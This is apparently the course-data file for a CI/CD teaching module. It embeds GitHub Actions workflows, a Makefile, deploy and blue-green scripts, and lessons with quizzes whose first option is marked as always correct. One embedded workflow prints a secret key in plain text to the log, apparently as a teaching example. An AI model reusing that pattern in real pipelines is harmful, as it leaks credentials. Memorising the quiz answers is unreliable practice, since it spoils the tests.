/* Stage 6: CI/CD.
   In every quiz question and every "pick" challenge, the FIRST option is the correct one. The app shuffles them.
   Text supports `code` and **bold** only.
   DQ.labs (in sim-06.js) prepares the simulator for each lesson. tests.html runs the commands and compares the output. */
(function () {
  const c = (goal, cmd, parts, out, more) => Object.assign({ os: 'all', goal, cmd, parts, out }, more);
  const q = (question, o, w) => ({ q: question, o, w });
  const S = { sample: true };
  const L = note => ({ sample: true, check: true, note }); // ids and times differ, the rest is tested
  const QUIET = '(no message means it worked)';
  const doc = (title, url, by) => ({ title, url, by });
  const gh = (path, title) => doc(title, 'https://docs.github.com/en/' + path, 'GitHub');
  const vid = (id, title, teacher, lang) => ({ id, title, teacher, lang });

  const SETUP = `      - uses: actions/checkout@v7
      - uses: actions/setup-python@v7
        with:
          python-version: "3.12"
`;
  const F = {
    S6_HELLO: `name: CI

on: push

jobs:
  check:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
      - name: Look at the files
        run: ls
      - name: Does the menu API answer?
        run: python3 -c "import app; print(app.answer('/health'))"
`,
    S6_TEST: `"""Tests for the ChaiCart menu API. Run them with: python3 -m unittest -v"""
import unittest

import app


class MenuTest(unittest.TestCase):
    def test_health_is_ok(self):
        status, data = app.answer("/health")
        self.assertEqual(status, 200)
        self.assertEqual(data["status"], "ok")

    def test_menu_has_four_teas(self):
        status, data = app.answer("/menu")
        self.assertEqual(status, 200)
        self.assertEqual(len(data["items"]), 4)

    def test_prices_are_sensible(self):
        status, data = app.answer("/menu")
        for item in data["items"]:
            self.assertTrue(5 <= item["price"] <= 100, item)

    def test_unknown_page_gives_404(self):
        status, data = app.answer("/coffee")
        self.assertEqual(status, 404)


if __name__ == "__main__":
    unittest.main()
`,
    S6_CI: `name: CI

on:
  push:
    branches: [main]
  pull_request:

permissions:
  contents: read

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
${SETUP}      - name: Run the tests
        run: python3 -m unittest -v
`,
    S6_RULE: `{
  "name": "protect-main",
  "target": "branch",
  "enforcement": "active",
  "conditions": { "ref_name": { "include": ["~DEFAULT_BRANCH"], "exclude": [] } },
  "rules": [
    { "type": "pull_request", "parameters": {
        "required_approving_review_count": 0,
        "dismiss_stale_reviews_on_push": false,
        "require_code_owner_review": false,
        "require_last_push_approval": false,
        "required_review_thread_resolution": false } },
    { "type": "required_status_checks", "parameters": {
        "strict_required_status_checks_policy": false,
        "required_status_checks": [ { "context": "test" } ] } }
  ]
}
`,
    S6_MAKE: `VERSION ?= dev
NAME := chaicart-$(VERSION)

.PHONY: test package check clean

test:
	python3 -m unittest

package: test
	mkdir -p dist
	tar -czf dist/$(NAME).tar.gz app.py requirements.txt
	cd dist && sha256sum $(NAME).tar.gz > $(NAME).tar.gz.sha256

check:
	cd dist && sha256sum -c $(NAME).tar.gz.sha256

clean:
	rm -rf dist
`,
    S6_PACKAGE: `name: CI

on:
  push:
    branches: [main]
  pull_request:

permissions:
  contents: read

jobs:
  package:
    runs-on: ubuntu-latest
    steps:
${SETUP}      - name: Test and package
        run: make package VERSION="\${GITHUB_SHA::7}"
      - name: Keep the package
        uses: actions/upload-artifact@v7
        with:
          name: chaicart
          path: dist/
          if-no-files-found: error
          retention-days: 7
`,
    S6_FAST: `name: CI

on:
  push:
    branches: [main]
  pull_request:

permissions:
  contents: read

concurrency:
  group: ci-\${{ github.ref }}
  cancel-in-progress: \${{ github.event_name == 'pull_request' }}

jobs:
  lint:
    runs-on: ubuntu-latest
    timeout-minutes: 5
    steps:
      - uses: actions/checkout@v7
      - name: Check the shell scripts
        run: shellcheck *.sh

  test:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    strategy:
      fail-fast: false
      matrix:
        python: ["3.12", "3.13"]
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-python@v7
        with:
          python-version: \${{ matrix.python }}
          cache: pip
      - run: pip install -r requirements.txt
      - run: make test

  package:
    needs: [lint, test]
    if: github.ref == 'refs/heads/main'
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
${SETUP}      - run: make package VERSION="\${GITHUB_SHA::7}"
      - uses: actions/upload-artifact@v7
        with:
          name: chaicart
          path: dist/
`,
    S6_IMAGE: `name: Image

on:
  push:
    branches: [main]

permissions:
  contents: read

jobs:
  image:
    runs-on: ubuntu-latest
    timeout-minutes: 15
    permissions:
      contents: read
      packages: write
    steps:
      - uses: actions/checkout@v7
      - name: Run the tests
        run: python3 -m unittest
      - name: Choose the name of the image
        run: echo "IMAGE=ghcr.io/\${GITHUB_REPOSITORY,,}:$GITHUB_SHA" >> "$GITHUB_ENV"
      - name: Build the image
        run: docker build -t "$IMAGE" .
      - name: Try the image
        run: |
          docker run -d --name try -p 127.0.0.1:8000:8000 "$IMAGE"
          curl --silent --fail --retry 10 --retry-all-errors http://127.0.0.1:8000/health
      - name: Sign in to the registry
        env:
          TOKEN: \${{ github.token }}
        run: echo "$TOKEN" | docker login ghcr.io -u "$GITHUB_ACTOR" --password-stdin
      - name: Push the image
        run: docker push "$IMAGE"
`,
    S6_SECRET: `name: Tell the team

on: workflow_dispatch

permissions: {}

jobs:
  tell:
    runs-on: ubuntu-latest
    steps:
      - name: Use the key
        env:
          TEAM_KEY: \${{ secrets.TEAM_KEY }}
        run: |
          test -n "$TEAM_KEY" || { echo "TEAM_KEY is missing"; exit 1; }
          echo "The key has \${#TEAM_KEY} characters"
          echo "The key is $TEAM_KEY"
`,
    S6_COMPOSE: `services:
  api:
    image: \${IMAGE:-chaicart}:\${TAG:?use ./deploy.sh TAG}
    environment:
      VERSION: \${TAG}
    ports:
      - "127.0.0.1:8080:8000"
    restart: unless-stopped
`,
    S6_DEPLOY: `#!/bin/bash
# Usage: ./deploy.sh TAG
# Starts this version. If it does not get healthy, the old version comes back.
set -euo pipefail
cd "$(dirname "$0")"

new=\${1:?Usage: ./deploy.sh TAG}
old=$(cat .deployed 2>/dev/null || true)

start() {
  TAG=$1 docker compose up -d --wait --wait-timeout 90
}

echo "Deploy $new (now: \${old:-nothing})"
if start "$new"; then
  echo "$new" > .deployed
  echo "OK: $new is live"
  exit 0
fi

echo "FAILED: $new is not healthy" >&2
if [ -n "$old" ]; then
  start "$old"
  echo "Rolled back to $old" >&2
fi
exit 1
`,
    S6_COLORS: `services:
  blue:
    image: chaicart:\${BLUE:-1.0}
    environment:
      VERSION: \${BLUE:-1.0}
    ports:
      - "127.0.0.1:8001:8000"
  green:
    image: chaicart:\${GREEN:-2.0}
    environment:
      VERSION: \${GREEN:-2.0}
    ports:
      - "127.0.0.1:8002:8000"
`,
    S6_SITE: `server {
    listen 8080;
    location / {
        proxy_pass http://chaicart;
    }
}
`,
    S6_SWITCH: `#!/bin/bash
# Usage: sudo ./switch.sh blue|green
set -euo pipefail

case "\${1:-}" in
  blue)  port=8001 ;;
  green) port=8002 ;;
  *) echo "Usage: sudo ./switch.sh blue|green" >&2; exit 2 ;;
esac

if ! curl --silent --fail --max-time 3 "http://127.0.0.1:$port/health"; then
  echo "$1 does not answer. Nothing was changed." >&2
  exit 1
fi

echo "upstream chaicart { server 127.0.0.1:$port; }" > /etc/nginx/conf.d/live.conf
nginx -t
systemctl reload nginx
echo "Customers now see $1"
`,
    S6_FLAGS: `"""A small feature flag: which customers see the new feature?"""
import os
import sys
import zlib


def is_on(flag, customer):
    percent = int(os.environ.get(f"FLAG_{flag}", "0"))
    return zlib.crc32(f"{flag}:{customer}".encode()) % 100 < percent


if __name__ == "__main__":
    for name in sys.argv[1:]:
        print(name, "sees the", "new menu" if is_on("NEW_MENU", name) else "old menu")
`,
    S6_JENKINS: `pipeline {
    agent any
    options {
        timeout(time: 10, unit: 'MINUTES')
    }
    stages {
        stage('Test') {
            steps {
                sh 'make test'
            }
        }
        stage('Package') {
            when { branch 'main' }
            steps {
                sh 'make package VERSION=build-$BUILD_NUMBER'
                archiveArtifacts artifacts: 'dist/*'
            }
        }
    }
    post {
        failure {
            echo 'The pipeline failed. Read the first red step.'
        }
    }
}
`,
    S6_GITLAB: `stages:
  - test
  - package

default:
  image: python:3.12

test:
  stage: test
  script:
    - make test

package:
  stage: package
  script:
    - make package VERSION="$CI_COMMIT_SHORT_SHA"
  artifacts:
    paths:
      - dist/
    expire_in: 1 week
  rules:
    - if: $CI_COMMIT_BRANCH == "main"
`
  };
  Object.assign(DQ.stageFiles, F);
  const make = (name, text) => 'cat > ' + name + " <<'EOF'\n" + text + 'EOF';
  const CI = '.github/workflows/ci.yml', HUB = 'https://github.com/YOUR-NAME/chaicart';
  const PICK = 'Without a number, `gh` shows your runs. Choose one with the arrow keys and Enter.';
  const PIPE = 'With a pipe, `gh` cannot ask you which run you mean. So we give it the number of the newest one.';
  const RULE = 'With the rule of lesson 2, use a branch and a pull request, as in lesson 3.';
  const lastLog = (file, find) => 'gh run view --log $(gh run list --workflow ' + file + ' --limit 1 --json databaseId --jq ".[0].databaseId") | ' + find;
  const course = vid('oQQNG9Vj3Q0', 'GitHub Actions Full Course in Hindi | CI/CD Pipeline, Build & Deployment from Scratch', 'Code Step By Step', 'hi');

  DQ.lessons.push(
  {
    id: '6-1', stage: 6, minutes: 50, title: 'What is CI/CD? Your first workflow',
    goal: 'Explain CI and CD, and let GitHub check every push with a workflow that you wrote.',
    why: ['Friday, 18:00. Ravi copies a new version to the server by hand. He forgets one file, and the shop is closed all evening.', 'A machine never forgets a step. With **CI/CD** every change is checked in the same way, at every hour, before customers see it.'],
    terms: [['CI', 'Continuous integration. Everybody brings small changes together often, and a machine checks each one.'], ['CD', 'Continuous delivery: every good change is ready to go live, and a person presses the button. Continuous deployment: it goes live without a button.'], ['Pipeline', 'The fixed row of steps from a change to customers.'], ['Workflow', 'A pipeline in GitHub Actions. It is a YAML file in the folder `.github/workflows`.'], ['Event', 'What starts a workflow, such as a push.'], ['Job', 'A group of steps that run on the same machine.'], ['Step', 'One command, or one ready-made action.'], ['Runner', 'The machine that does the job. GitHub lends you a new, empty one each time.']],
    explain: [
      ['What the letters mean', ['**CI** answers: is this change good? It gets the code, builds it and tests it.', '**CD** answers: how does the good change reach customers? It keeps the result, and brings it to the servers.', 'Small changes are the secret. Ten lines are easy to check and easy to take back. Ten thousand lines are not.']],
      ['How a workflow is built', ['`on` names the **event**.', '`jobs` holds one or more jobs. Each has a name that you choose, here `check`.', '`runs-on` chooses the machine.', '`steps` are done from top to bottom. `uses` takes a ready-made action. `run` is a normal shell command.']],
      ['The runner is empty', 'Each job starts on a new machine. Your code is not there. So the first step is nearly always `actions/checkout`, which gets it. After the job the machine is deleted.'],
      ['Green or red', 'It is the exit code that you know from Stage 4. A step with code 0 is green. With any other code the step is red, the next steps are skipped, and the job has failed.'],
      ['Does this cost money?', ['For a **public** repository the normal runners are free.', 'For a **private** one, the free plan includes a fixed amount of use each month. We read this on the price page of GitHub in December 2026: 12 US dollars, about 2,000 minutes on Linux. Without a payment method GitHub then stops the runs. With one, you can pay more, so set a budget first.', '**Free local way:** run the same commands on your practice server. The tool `act` can also run workflows on your own machine with Docker.']]
    ],
    analogy: 'A pipeline is the **kitchen line** of a big tea shop. Each cup passes the same stations: water, tea, milk, a taste. If the taste is wrong, the cup goes back and no customer gets it. Nobody says "it is late, today we skip the taste".',
    diagram: { title: 'From push to answer', type: 'flow', items: [['Push', 'The event'], ['Workflow', 'GitHub reads ci.yml'], ['Runner', 'A new, empty machine'], ['Steps', 'Get the code, run commands'], ['Result', 'Green or red']] },
    commandIntro: 'You need the repository `chaicart` from Stage 3 with `app.py` from Stage 5 in it, and the tool `gh`. Write your own GitHub name for `YOUR-NAME`.',
    commands: [
      c('Make the folder for workflows', 'mkdir -p .github/workflows', [['.github', 'The dot belongs to the name'], ['workflows', 'GitHub looks only here']], QUIET),
      c('Write the first workflow', make(CI, F.S6_HELLO), [['on: push', 'The event: any push'], ['runs-on: ubuntu-latest', 'A machine with Ubuntu Linux'], ['uses: actions/checkout@v7', 'A ready-made action that gets your code, version 7'], ['name', 'The text that you see in the log'], ['run', 'A shell command'], ['app.answer(\'/health\')', 'Asks our program, without starting a server']], QUIET, { note: 'YAML counts spaces. Use two for each level, and never the Tab key.' }),
      c('Save it in Git', 'git add .github && git commit -m "Add the first workflow"', [['git add .github', 'The workflow is code, so it belongs in Git']], '[main bf4ab6e] Add the first workflow\n 1 file changed, 13 insertions(+)\n create mode 100644 .github/workflows/ci.yml', L('Your commit number is different.')),
      c('Push. This starts the workflow', 'git push', [['push', 'The event that we wrote in `on`']], 'To github.com:YOUR-NAME/chaicart.git\n   257100d..bf4ab6e  main -> main', L('A real push prints some more lines. If `main` is protected, make a branch first and push that one.')),
      c('List the runs', 'gh run list', [['gh run', 'Everything about workflow runs'], ['list', 'The newest is on top']], 'STATUS  TITLE                   WORKFLOW  BRANCH  EVENT  ID           ELAPSED  AGE\n✓       Add the first workflow  CI        main    push   20500104729  9s       less than a minute ago', L('While it runs, you see a star in place of the tick. The same list is on the website, under Actions.')),
      c('Wait for the result', 'gh run watch', [['watch', 'Follows a run until it ends']], '✓ main CI · 20500104729\nTriggered via push less than a minute ago\n\nJOBS\n✓ check in 6s (ID 20500000001)\n\n✓ Run CI (20500104729) completed with \'success\'', { sample: true, note: PICK }),
      c('Read what one step printed', lastLog('ci.yml', 'grep health'), [['view --log', 'The complete log of a run'], ['$(gh run list ...)', 'Finds the number of the newest run'], ['grep health', 'Only the lines with this word']], "check  Does the menu API answer?  2026-12-27T10:00:01Z (200, {'status': 'ok', 'version': '1.0'})", { sample: true, note: 'Shortened. ' + PIPE })
    ],
    errors: [
      ['Nothing happens after the push', 'The file is in the wrong folder, or its name does not end in `.yml` or `.yaml`.', 'It must be exactly `.github/workflows/ci.yml`. Look with `git ls-files`.'],
      ['"Invalid workflow file"', 'The YAML is wrong. Often the spaces are.', 'Open the run on the website. It names the line. The free tool `actionlint` finds such mistakes before the push.'],
      ["\"No module named 'app'\"", 'The runner has no code.', 'Add the step `uses: actions/checkout@v7` first.'],
      ['"refusing to allow an OAuth App to create or update workflow"', 'You push with HTTPS, and your sign-in may not change workflows.', 'Push with SSH as in Stage 3, or run `gh auth refresh -s workflow`.'],
      ['The job waits for a runner and never starts', 'The name after `runs-on` has a typing mistake.', 'Write `ubuntu-latest`.']
    ],
    task: { intro: 'Bring your own repository its first pipeline.', steps: ['Add the workflow from this lesson, and push it.', 'Find the run on the website under **Actions**. Open each step.', 'Add a step with `python3 --version` and a step with `df -h`. What kind of machine did you get?', 'Break `app.py` on purpose, for example the name of the function `answer`. Push, and find the red step.', 'Repair it. Push again until it is green.', 'Draw event, workflow, job, step and runner on paper.'], files: [['ci.yml', F.S6_HELLO]], check: ['I can explain CI and CD in two sentences', 'I had one red run, and I found the reason in the log', 'I know when runs can cost money'] },
    fix: { scene: 'Meena wrote a workflow. The file `app.py` is in the repository, but the run is red.', code: "jobs:\n  check:\n    runs-on: ubuntu-latest\n    steps:\n      - name: Does the menu API answer?\n        run: python3 -c \"import app\"\n\nModuleNotFoundError: No module named 'app'", ask: 'Which line is missing as the first step? Write it, starting with `- uses:` or `uses:`.', accept: [/^(-\s*)?uses:\s*["']?actions\/checkout@(v\d+(\.\d+)*|[0-9a-f]{40})["']?\s*(#.*)?$/], hint: 'What is on a new runner at the start?', answer: '- uses: actions/checkout@v7', why: 'A runner starts empty. The action `checkout` puts the files of the repository into its working folder.' },
    quiz: [
      q('What does CI do?', ['It checks every small change by machine', 'It buys new servers', 'It writes the code for you', 'It replaces Git'], 'CI brings changes together often, and builds and tests each one.'),
      q('Where must a workflow file be?', ['In `.github/workflows/`', 'In `/etc/github/`', 'In the README', 'Anywhere in the repository'], 'GitHub looks only in this folder.'),
      q('When is a step red?', ['When its command ends with an exit code that is not 0', 'When it prints the word "error"', 'When it takes longer than a minute', 'When it prints nothing'], 'Only the exit code counts, as in your Bash scripts.'),
      q('What is on a runner when a job begins?', ['A clean system, without your code', 'Your code and all files of the last run', 'The files of your laptop', 'The shop database'], 'So the first step gets the code.')
    ],
    interview: [['What is the difference between continuous delivery and continuous deployment?', 'With continuous delivery every good change is ready for production, and a person decides when. With continuous deployment each change that passes all checks goes live by itself.'], ['Why does CI help a team?', 'Problems are found minutes after the change, when it is small and fresh in the mind. Everybody sees the same result, and it does not depend on one laptop.'], ['Explain workflow, job and step in GitHub Actions.', 'A workflow is a YAML file that an event starts. It has jobs, and each job gets its own runner. A job has steps, which run one after the other on this runner.']],
    docs: [gh('actions/get-started/understand-github-actions', 'Understand GitHub Actions'), gh('actions/get-started/quickstart', 'Quickstart for GitHub Actions'), gh('actions/reference/workflows-and-actions/workflow-syntax', 'All keys of a workflow file'), gh('billing/concepts/product-billing/github-actions', 'What GitHub Actions costs'), doc('Continuous Integration', 'https://martinfowler.com/articles/continuousIntegration.html', 'Martin Fowler'), doc('act: run workflows on your own machine', 'https://nektosact.com/', 'nektos')],
    videos: [vid('R8_veQiYBjI', 'GitHub Actions Tutorial - Basic Concepts and CI/CD Pipeline with Docker', 'TechWorld with Nana', 'en'), vid('5Us_oDjaNNE', 'What are GitHub Actions | Step by Step for Beginners | Hindi', 'Automation Step by Step (Hindi)', 'hi')],
    cards: [['What is a runner?', 'The machine that does a job. It is new and empty each time.'], ['`uses` or `run`?', '`uses` takes a ready-made action. `run` is a shell command.'], ['What decides if a step is green?', 'Its exit code: 0 is green.'], ['For which repositories are the normal GitHub runners free?', 'For public ones. Private ones have a monthly limit.']]
  },
  {
    id: '6-2', stage: 6, minutes: 55, title: 'Test every change',
    goal: 'Let tests run on every pull request, and make a red test block the merge.',
    why: ['Somebody types 150 in place of 15. The program works, and nobody sees the mistake. The next morning lemon tea costs ten times as much.', 'A test finds this in one second. But only if it runs **every time**, and if nobody can go around it.'],
    terms: [['Unit test', 'A small program that checks one part of your code.'], ['Status check', 'The green or red result of a job, shown at a commit or pull request.'], ['Required check', 'A check that must be green before the merge.'], ['Ruleset', 'Rules for a branch on GitHub.'], ['Regression', 'Something that worked before, and is broken by a new change.'], ['Flaky test', 'A test that is sometimes green and sometimes red, with the same code.']],
    explain: [
      ['What to test first', ['Test what would hurt: prices, orders, sign-in.', 'Test the good way **and** the bad way, such as an unknown page.', 'When you repair a mistake, write a test for it. So it never comes back quietly.']],
      ['Three sizes of tests', ['**Unit tests** check one function. They take milliseconds, so write many.', '**Integration tests** check parts together, such as the API with its database. Write some.', '**End-to-end tests** use the shop like a customer. They are slow and break easily, so write few.']],
      ['Two events', ['`pull_request` checks a change **before** the merge. GitHub tests your branch as if it were already merged.', '`push` with `branches: [main]` checks `main` after the merge.', 'Without the filter, a push to a branch with an open pull request would start two runs.']],
      ['A red check alone stops nobody', 'GitHub shows a red cross, but the merge button still works. A **rule** makes the check required. Then nobody can merge a red change, also not at 18:00 on a Friday.'],
      ['Do not trust a flaky test', 'When a test is red without reason, people learn to press "run again". Then they do it with real mistakes too. Repair such a test, or take it out until it is repaired.']
    ],
    analogy: 'Tests are the **smoke detector** of the house. Nobody looks at it on good days. It must always be on, it must be loud, and nobody may take the battery out because dinner is late.',
    diagram: { title: 'A pull request with a required check', type: 'flow', items: [['Branch', 'You change a price'], ['Pull request', 'Starts the workflow'], ['Tests', 'Red or green'], ['Rule', 'Red blocks the merge'], ['main', 'Only green changes']] },
    commandIntro: 'The program `app.py` already has the function `answer(path)`. We can test it without a web server. This is a good reason to keep the thinking and the web part of a program apart.',
    commands: [
      c('Write four tests', make('test_app.py', F.S6_TEST), [['import app', 'The program that we test'], ['class MenuTest(unittest.TestCase)', 'A group of tests'], ['def test_...', 'Each function that starts with `test` is one test'], ['assertEqual(a, b)', 'Red, when a and b are different'], ['5 <= price <= 100', 'A price outside this range is surely a typing mistake']], QUIET),
      c('Run them on your machine first', 'python3 -m unittest -v', [['-m unittest', 'The test tool of Python. It finds the files `test*.py`'], ['-v', 'Shows the name of each test']], 'test_health_is_ok (test_app.MenuTest.test_health_is_ok) ... ok\ntest_menu_has_four_teas (test_app.MenuTest.test_menu_has_four_teas) ... ok\ntest_prices_are_sensible (test_app.MenuTest.test_prices_are_sensible) ... ok\ntest_unknown_page_gives_404 (test_app.MenuTest.test_unknown_page_gives_404) ... ok\n\n----------------------------------------------------------------------\nRan 4 tests in 0.001s\n\nOK', L('The time is different on your machine.')),
      c('Write the workflow', 'mkdir -p .github/workflows\n' + make(CI, F.S6_CI), [['push: branches: [main]', 'Only pushes to `main`'], ['pull_request:', 'Every pull request. The colon with nothing behind it means: the normal settings'], ['permissions: contents: read', 'The job may only read the code. You learn more in lesson 6'], ['setup-python@v7', 'Installs the Python version that we name'], ['"3.12"', 'With quotes! Without them YAML reads 3.10 as the number 3.1'], ['test:', 'The name of the job. This is also the name of the check']], QUIET),
      c('Bring both files to GitHub', 'git add test_app.py .github && git commit -m "Add tests and CI" && git push', [['&&', 'The next command runs only if the last one worked']], '[main 4b31ff2] Add tests and CI\n 2 files changed, 49 insertions(+)\n create mode 100644 .github/workflows/ci.yml\n create mode 100644 test_app.py\nTo github.com:YOUR-NAME/chaicart.git\n   257100d..4b31ff2  main -> main', L('If `main` is already protected, use a branch and a pull request here.')),
      c('Write the rule for main', make('~/protect-main.json', F.S6_RULE), [['~DEFAULT_BRANCH', 'The main branch, whatever its name is'], ['pull_request', 'Changes need a pull request'], ['required_status_checks', 'These checks must be green'], ['"context": "test"', 'The name of our job']], QUIET, { note: 'You can also click it: Settings, Rules, Rulesets, New branch ruleset. For public repositories this is free.' }),
      c('Turn the rule on', "gh api --method POST 'repos/{owner}/{repo}/rulesets' --input ~/protect-main.json --jq .enforcement", [['gh api', 'Sends a request to the API of GitHub'], ['{owner}/{repo}', '`gh` writes your repository here'], ['--input', 'The file with the rule'], ['--jq', 'Shows only this field of the answer']], 'active'),
      c('Make a bad change in a branch', 'git switch -c new-price && sed -i \'s/"lemon", 15/"lemon", 150/\' app.py && git commit -am "New price for lemon tea"', [['git switch -c', 'A new branch'], ['sed -i', 'Changes the text in the file: 15 becomes 150']], "Switched to a new branch 'new-price'\n[new-price 79d3116] New price for lemon tea\n 1 file changed, 1 insertion(+), 1 deletion(-)", L('Your commit number is different.')),
      c('Open a pull request', 'git push -u origin new-price && gh pr create --title "New price for lemon tea" --body "Lemons cost more now."', [['push -u', 'Sends the new branch'], ['gh pr create', 'This is the event `pull_request`']], "remote: Create a pull request for 'new-price' on GitHub by visiting:\nremote:      " + HUB + "/pull/new/new-price\nTo github.com:YOUR-NAME/chaicart.git\n * [new branch]      new-price -> new-price\nbranch 'new-price' set up to track 'origin/new-price'.\n" + HUB + '/pull/1', L('The number of your pull request can be different.')),
      c('Look at the checks', 'gh pr checks', [['pr checks', 'The status checks of this pull request'], ['--watch', 'Add this to wait until they are ready']], 'Some checks were not successful\n0 cancelled, 1 failing, 0 successful, 0 skipped, and 0 pending checks\n\nX  CI/test  8s', { sample: true, check: true, fails: true, note: 'The real table also has a link to each log. The exit code is 1, so a script can use it.' })
    ],
    errors: [
      ['"Ran 0 tests" or "NO TESTS RAN"', 'The file does not start with `test`, or the functions do not.', 'Name the file `test_app.py` and the functions `test_...`.'],
      ['The required check says "Expected. Waiting for status to be reported"', 'The rule names a job that does not exist, or the workflow did not start for this change.', 'The name in the rule must be exactly the name of the job. Do not use `paths` filters in a workflow with a required check.'],
      ['"The version \'3.1\' was not found"', 'You wrote `python-version: 3.10` without quotes.', 'Write `"3.10"`.'],
      ['Green on your machine, red on GitHub', 'A file is missing in Git, or the versions are different.', 'Look at `git status`, and compare the first lines of the log.'],
      ['"Repository rule violations found for refs/heads/main"', 'You pushed directly to `main`. The rule works!', 'Make a branch and open a pull request.']
    ],
    task: { intro: 'Protect your own `main`.', steps: ['Write at least four tests. One of them checks a bad case.', 'Change the program, so that each test is red once. A test that was never red proves nothing.', 'Add the workflow with both events.', 'Make the check `test` required, with the file or with clicks.', 'Open a pull request with a mistake. Try to merge it.', 'Repair it in the same branch, and merge when it is green.'], files: [['test_app.py', F.S6_TEST], ['ci.yml', F.S6_CI], ['protect-main.json', F.S6_RULE]], check: ['Each of my tests was red once', 'GitHub refused to merge my red pull request', 'I can explain the difference between `push` and `pull_request`'] },
    fix: { scene: 'The team wants to use Python 3.10. The run ends with an error, although this version exists.', code: "- uses: actions/setup-python@v7\n  with:\n    python-version: 3.10\n\nThe version '3.1' with architecture 'x64' was not found", ask: 'Write the correct line `python-version: ...`.', accept: [/^python-version:\s*(["'])3\.10\1$/], hint: 'How does YAML read 3.10 when it thinks that it is a number?', answer: 'python-version: "3.10"', why: 'Without quotes, YAML reads a number. For numbers, 3.10 and 3.1 are the same. With quotes it stays a text.' },
    quiz: [
      q('A test is red in a pull request, but there is no rule. What happens?', ['People can still press the merge button', 'GitHub deletes the branch', 'GitHub repairs the code', 'The merge is impossible'], 'Only a required check blocks the merge.'),
      q('Which tests should you have most of?', ['Unit tests, because they are fast', 'End-to-end tests, because they are complete', 'Tests by hand', 'Only one very big test'], 'Fast tests give an answer while you still remember the change.'),
      q('What does a flaky test do to a team?', ['People stop believing in red', 'It makes the pipeline faster', 'It finds more mistakes', 'Nothing'], 'When red often means nothing, a real mistake goes through too.'),
      q('Why do we make each new test red once?', ['To see that it can find a mistake', 'Because GitHub needs it', 'To make it faster', 'To get more runs'], 'A test that can never fail protects nothing.')
    ],
    interview: [['How do you stop broken code from reaching main?', 'Changes come only by pull request. The tests run on every pull request, and a branch rule makes the check required. So a red change cannot be merged.'], ['What is the test pyramid?', 'Many fast unit tests at the bottom, fewer integration tests in the middle, and a few end-to-end tests on top. So the pipeline is fast, and the most important ways are still covered.'], ['A test is green on your laptop and red in CI. What do you do?', 'I read the log from the first error. Then I compare versions, environment variables and files that are not in Git. I try to repeat it in a clean container.']],
    docs: [gh('actions/tutorials/build-and-test-code/python', 'Build and test Python'), gh('actions/reference/workflows-and-actions/events-that-trigger-workflows', 'Events that start a workflow'), gh('pull-requests/reference/status-checks', 'Status checks'), gh('repositories/configuring-branches-and-merges-in-your-repository/managing-rulesets/available-rules-for-rulesets', 'Rules for branches'), doc('unittest', 'https://docs.python.org/3/library/unittest.html', 'Python'), doc('gh pr checks', 'https://cli.github.com/manual/gh_pr_checks', 'GitHub CLI')],
    videos: [vid('gzGYCuP5WyE', 'Run Python Tests on Pull Requests with GitHub Actions | Lesson 22', 'Digital Tech-IQ', 'en'), vid('uFcXrWT4f80', 'GitHub Actions Tutorial | Run Automated Tests', "Andy's Tech Tutorials", 'en'), course],
    cards: [['What makes a red check block a merge?', 'A rule that makes this check required.'], ['Why quotes in `python-version: "3.10"`?', 'Without them YAML reads the number 3.1.'], ['What is a regression?', 'Something that worked, and is broken by a new change.'], ['Which event checks a change before the merge?', '`pull_request`']]
  },
  {
    id: '6-3', stage: 6, minutes: 50, title: 'Build tools and artifacts',
    goal: 'Give your project one command for every job, and keep the finished package of each run.',
    why: ['Priya tests with one command, Ravi with another, and the pipeline with a third. So "green" means three different things.', 'With a build tool everybody types `make test`. And the pipeline makes **one package**, tests it, and brings exactly this package to the server.'],
    terms: [['Build', 'Turn the source code into something that you can run or deliver.'], ['Build tool', 'A program that knows the steps and their order, such as `make`, npm or Maven.'], ['Target', 'The name of a job in a Makefile.'], ['Artifact', 'A file that a build made, such as a package. You keep it.'], ['Checksum', 'A short number, calculated from a file. If one letter changes, the number is completely different.'], ['Dependency', 'Code of other people that your program needs.'], ['Semantic versioning', 'Version numbers with a meaning: `2.4.1` is MAJOR.MINOR.PATCH.']],
    explain: [
      ['The same idea in every language', ['**Python, Bash, Go:** `make` is common, and we use it here.', '**JavaScript:** npm. `npm ci` installs exactly the versions of the lock file, and `npm test` runs the tests.', '**Java:** Maven or Gradle. `mvn package` compiles, tests and makes a `.jar` file.', 'You do not need to know all of them. Look for the file: `Makefile`, `package.json` or `pom.xml`. It shows how to build the project.']],
      ['How make thinks', ['`package: test` means: before `package`, do `test`.', 'If one line fails, `make` stops. So a package without good tests cannot exist.', 'Normally a target is a **file**, and `make` builds it only when it is missing or old. `.PHONY` says: these names are only jobs, not files.', 'The lines below a target must start with a **Tab**, not with spaces.']],
      ['Build once, use everywhere', ['Do not build a new package for the test and another one for the customers. Between both, something can change.', 'Build **one** time, give it a number, and bring the same file from place to place.', 'Settings that differ, such as passwords and addresses, come from outside, as environment variables.']],
      ['Which number?', ['For people: `2.4.1`. A new PATCH repairs something, a new MINOR adds something, a new MAJOR breaks something old.', 'For machines: the commit number. It says exactly from which code the package comes.']],
      ['Artifacts are not a store for ever', 'GitHub keeps artifacts for some days, and they use storage. For versions that customers use, you need a registry or a release. You do this in lesson 5.']
    ],
    analogy: 'A package is a **sealed box of tea** from the factory. The quality check tastes this box, and this same box goes to the shop. Nobody mixes a new box behind the shop door. The checksum is the **seal**: when it is broken, you do not sell the tea.',
    diagram: { title: 'One package, many places', type: 'flow', items: [['Code', 'One commit'], ['make test', 'Must be green'], ['make package', 'One file and its checksum'], ['Artifact', 'Kept by the pipeline'], ['Servers', 'Always the same file']] },
    commandIntro: 'Install the tool once with `sudo apt install -y make`. The GitHub runner already has it.',
    commands: [
      c('Write the Makefile', make('Makefile', F.S6_MAKE), [['VERSION ?= dev', 'A variable. `?=` means: only if nobody gave another value'], ['$(VERSION)', 'Puts the value in. In a Makefile we use round brackets'], ['.PHONY', 'These targets are jobs, not files'], ['package: test', 'First `test`, then `package`'], ['sha256sum', 'Calculates the checksum']], QUIET, { note: 'Check with `cat -A Makefile` that the lines below a target start with `^I`. This is the Tab. If your editor made spaces, write the Tabs again.' }),
      c('Run only the tests', 'make test', [['make test', 'Does the target `test`. First it prints the command']], 'python3 -m unittest\n....\n----------------------------------------------------------------------\nRan 4 tests in 0.001s\n\nOK', L('One dot is one good test.')),
